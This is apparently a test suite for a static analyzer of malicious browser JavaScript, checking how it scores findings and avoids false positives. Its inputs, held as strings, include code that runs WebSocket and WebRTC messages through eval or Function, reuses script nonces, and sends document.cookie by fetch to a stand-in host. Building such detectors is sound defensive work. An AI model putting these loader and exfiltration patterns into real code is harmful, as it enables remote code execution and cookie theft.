import test from 'node:test';
import assert from 'node:assert/strict';
import { readFile } from 'node:fs/promises';
import { analyzeSync as analyze, RULES } from '../src/index.js';

const ids = (report) => report.findings.map((finding) => finding.id);

test('detects dynamic execution sinks and does not execute submitted code', () => {
  const report = analyze('globalThis.__fixtureRan = true; eval(input); new Function(input); setTimeout(input, 1);');
  assert.ok(ids(report).includes('dynamic-code-execution'));
  assert.equal(globalThis.__fixtureRan, undefined);
  assert.doesNotThrow(() => JSON.stringify(report));
});

test('extracts a WebSocket endpoint from constructor syntax', () => {
  const report = analyze("const ws = new WebSocket('wss://control.example.net/socket');");
  assert.ok(ids(report).includes('websocket'));
  assert.ok(report.indicators.websocketUrls.includes('wss://control.example.net/socket'));
});

test('traces a buffered WebRTC message through a helper to execution', () => {
  const source = `
    const kind = 'RTCPeerConnection', endpoint = 'turn:api.example.com:443';
    const peer = new window[kind]({iceServers: [{urls: endpoint}], iceTransportPolicy: 'relay'});
    const channel = peer.createDataChannel(location.href), chunks = [];
    channel.onmessage = event => chunks.push(event.data);
    function run(code) {
      const script = document.createElement('script');
      const existing = document.querySelector('script');
      script.nonce = existing.nonce;
      script.textContent = code; document.head.appendChild(script);
      Function(code)();
    }
    channel.onclose = () => run(chunks.join(''));
  `;
  const report = analyze(source);
  assert.ok(ids(report).includes('webrtc'));
  assert.ok(ids(report).includes('script-nonce-reuse'));
  assert.ok(ids(report).includes('dynamic-code-execution'));
  assert.ok(report.indicators.domains.includes('api.example.com'));
  assert.ok(!ids(report).includes('remote-code-execution-chain'));
  assert.ok(ids(report).includes('webrtc-code-execution'));
  assert.equal(report.risk, 'critical');
  assert.ok(!ids(analyze('const options = {}; options.nonce = other.nonce;')).includes('script-nonce-reuse'));
});

test('traces buffered gzip messages through a promise and named execution callback', () => {
  const report = analyze(`
    function execute(e) { try { Function(e)(); } catch (error) {} }
    function flush() {
      new Response(new Blob(chunks).stream().pipeThrough(new DecompressionStream('gzip'))).text().then(execute);
    }
    var t = 'RTCPeerConnection', peer = new window[t]({iceServers: []});
    var channel = peer.createDataChannel(location.href), chunks = [];
    channel.onmessage = function(e) { var data = e.data; chunks.push(data); };
    channel.onclose = function() { flush(); };
  `);
  const finding = report.findings.find((item) => item.id === 'webrtc-code-execution');
  assert.ok(finding);
  assert.match(finding.evidence.snippet, /Function\(e\)/);
  assert.match(finding.evidence.occurrences[0].detail, /WebRTC message data/);
});

test('does not connect unrelated messages, buffers, callbacks, or shadowed names to execution', () => {
  const cases = [
    `const p = new RTCPeerConnection(); const c = p.createDataChannel('x'); c.onmessage = e => console.log(e.data); eval(other);`,
    `const p = new RTCPeerConnection(); const c = p.createDataChannel('x'); let buffer = []; c.onmessage = e => buffer.push(e.data); eval(other.join(''));`,
    `const p = new RTCPeerConnection(); const c = p.createDataChannel('x'); c.onmessage = e => console.log(e.data); function f(e) { eval(e); }`,
    `const p = new RTCPeerConnection(); const c = p.createDataChannel('x'); c.onmessage = e => consume(e.data); function consume(data) { eval('constant'); }`,
    `new RTCPeerConnection(); unrelated.onmessage = e => eval(e.data);`,
    `const p = new RTCPeerConnection(); const c = p.createDataChannel('x'); c.onmessage = e => eval(unrelated(e.data));`,
  ];
  for (const source of cases) assert.ok(!ids(analyze(source)).includes('webrtc-code-execution'), source);
});

test('detects network requests and sensitive browser data access', () => {
  const report = analyze("fetch('https://example.net/upload', {body: document.cookie}); localStorage.getItem('key');");
  assert.ok(ids(report).includes('network-request'));
  assert.ok(ids(report).includes('sensitive-browser-data'));
});

test('detects dynamic script source assignment without treating standalone Blob creation as injection', () => {
  const report = analyze("const s = document.createElement('script'); s.src = remote; document.body.appendChild(s); URL.createObjectURL(new Blob([payload], {type: 'text/javascript'}));");
  assert.ok(ids(report).includes('script-injection'));
  assert.ok(!ids(report).includes('blob-code'));
});

test('reports static decoding and obfuscation signals', () => {
  const report = analyze("const x = atob('SGVsbG8gZnJvbSBzdGF0aWMgZGF0YQ==');");
  assert.ok(ids(report).includes('obfuscation'));
  assert.ok(report.decodedStrings.some((value) => value.decoded === 'Hello from static data'));
});

test('reports malformed source without throwing or leaking a stack', () => {
  const report = analyze('const x = ;');
  assert.ok(report.metadata.diagnostics.some((value) => value.includes('parse')));
  assert.doesNotThrow(() => JSON.stringify(report));
  assert.ok(!JSON.stringify(report).includes('stack'));
});

test('supplied backdoor fixture is critical with a direct message callback sink', async () => {
  const fixture = await readFile(new URL('./fixtures/websocket-backdoor.js', import.meta.url), 'utf8');
  const source = fixture.slice(3, fixture.lastIndexOf('*/'));
  const report = analyze(source);
  assert.equal(report.risk, 'critical');
  assert.ok(ids(report).includes('remote-code-execution-chain'));
  assert.ok(report.score <= 100);
  assert.equal(globalThis.__fixtureRan, undefined);
});

test('unrelated WebSocket and eval are not joined into a critical chain', () => {
  const report = analyze("const ws = new WebSocket('wss://example.net'); ws.addEventListener('message', e => console.log(e.data)); eval(other);");
  assert.ok(!ids(report).includes('remote-code-execution-chain'));
  assert.notEqual(report.risk, 'critical');
});

test('nested functions and unrelated listeners do not prove direct callback execution', () => {
  const nested = analyze("const ws = new WebSocket('wss://example.net'); ws.addEventListener('message', e => { function later() { eval(e.data); } });");
  const unrelated = analyze("new WebSocket('wss://example.net'); other.addEventListener('message', e => eval(e.data));");
  assert.ok(!ids(nested).includes('remote-code-execution-chain'));
  assert.ok(!ids(unrelated).includes('remote-code-execution-chain'));
});

test('same variable name in another function does not prove a WebSocket callback', () => {
  const report = analyze("function setup() { const ws = new WebSocket('wss://example.net'); } function unrelated(ws) { ws.addEventListener('message', e => eval(e.data)); }");
  assert.ok(!ids(report).includes('remote-code-execution-chain'));
  assert.notEqual(report.risk, 'critical');
});

test('reassigned socket variable does not prove a WebSocket callback', () => {
  const report = analyze("let ws = new WebSocket('wss://example.net'); ws = unrelated; ws.addEventListener('message', e => eval(e.data));");
  assert.ok(!ids(report).includes('remote-code-execution-chain'));
});

test('empty and function timer calls do not become dynamic execution or a critical chain', () => {
  const report = analyze("const ws = new WebSocket('wss://example.net'); ws.addEventListener('message', () => { setTimeout(); setInterval(); setTimeout(() => {}, 1); });");
  assert.ok(!ids(report).includes('dynamic-code-execution'));
  assert.ok(!ids(report).includes('remote-code-execution-chain'));
  assert.notEqual(report.risk, 'critical');
});

test('socket reassignment in a nested block removes critical-chain proof', () => {
  const report = analyze("let ws = new WebSocket('wss://example.net'); { ws = other; } ws.addEventListener('message', e => eval(e.data));");
  assert.ok(!ids(report).includes('remote-code-execution-chain'));
});

test('assignment in an uncalled nested function does not erase outer WebSocket proof', () => {
  const report = analyze("let ws = new WebSocket('wss://example.net'); function unused() { ws = other; } ws.onmessage = e => eval(e.data);");
  assert.ok(ids(report).includes('remote-code-execution-chain'));
  assert.equal(report.risk, 'critical');
});

test('valid classic-script with syntax is analyzed', () => {
  const report = analyze('with (obj) { eval(code); }');
  assert.ok(ids(report).includes('dynamic-code-execution'));
  assert.match(report.metadata.diagnostics.join(), /could not be resolved statically/);
});

test('score gives a per-rule explanation and remains capped', () => {
  const report = analyze("const ws = new WebSocket('wss://example.net'); ws.onmessage = e => eval(e.data); fetch('https://example.net', {body: document.cookie}); document.createElement('script'); new Blob(['x']); atob('SGVsbG8gZnJvbSBzdGF0aWMgZGF0YQ==');");
  assert.equal(report.score, 100);
  assert.ok(report.scoreBreakdown.some((item) => item.id === 'remote-code-execution-chain' && item.points === 70));
});

test('reports dynamically executed code that cannot be recovered', () => {
  const report = analyze("(function (key) { var code = text.charCodeAt(0) ^ key.charCodeAt(0); try { new Function(code)(); } catch {} })(window.location.hostname);");
  assert.ok(report.findings.some((finding) => finding.id === 'dynamic-code-execution'));
  assert.ok(report.findings.some((finding) => finding.id === 'opaque-code'));
  assert.equal(report.verdict.confidence, 'low');
  assert.ok(report.verdict.reasons.some((reason) => reason.includes('dynamic execution sink')));
  assert.ok(!analyze('new Function("return 1")()').findings.some((finding) => finding.id === 'opaque-code'));
});

test('every rule has an example for the rule list on the page', () => {
  for (const [id, rule] of Object.entries(RULES)) assert.ok(rule.example, id);
});

test('socket triage is a co-occurrence, distinct from a confirmed flow and from unrelated tags', () => {
  const messages = 'const s=new WebSocket(testEndpoint); s.onmessage=()=>{};';
  const calc = 'new Function("return 1");';
  const report = analyze(messages + calc);
  assert.ok(ids(report).includes('socket-execution-review'));
  assert.ok(!ids(report).includes('remote-code-execution-chain'));
  assert.equal(report.scoreBreakdown.find(x=>x.id==='socket-execution-review').points, 0);
  for (const s of [messages,calc,'<script>'+messages+'</script><script>'+calc+'</script>']) {
    assert.ok(!ids(analyze(s)).includes('socket-execution-review'));
  }
});

test('payment field review requires independent context in the same parsed script', () => {
  const labels = 'void "cc-number"; void "cc-csc";';
  const context = 'void document.cookie; void atob("YQ==");';
  assert.ok(ids(analyze(labels + context)).includes('checkout-review'));
  for (const s of [context, labels, '/* cc-number cc-csc */' + context, labels + 'void document.cookie;']) {
    assert.ok(!ids(analyze(s)).includes('checkout-review'));
  }
});
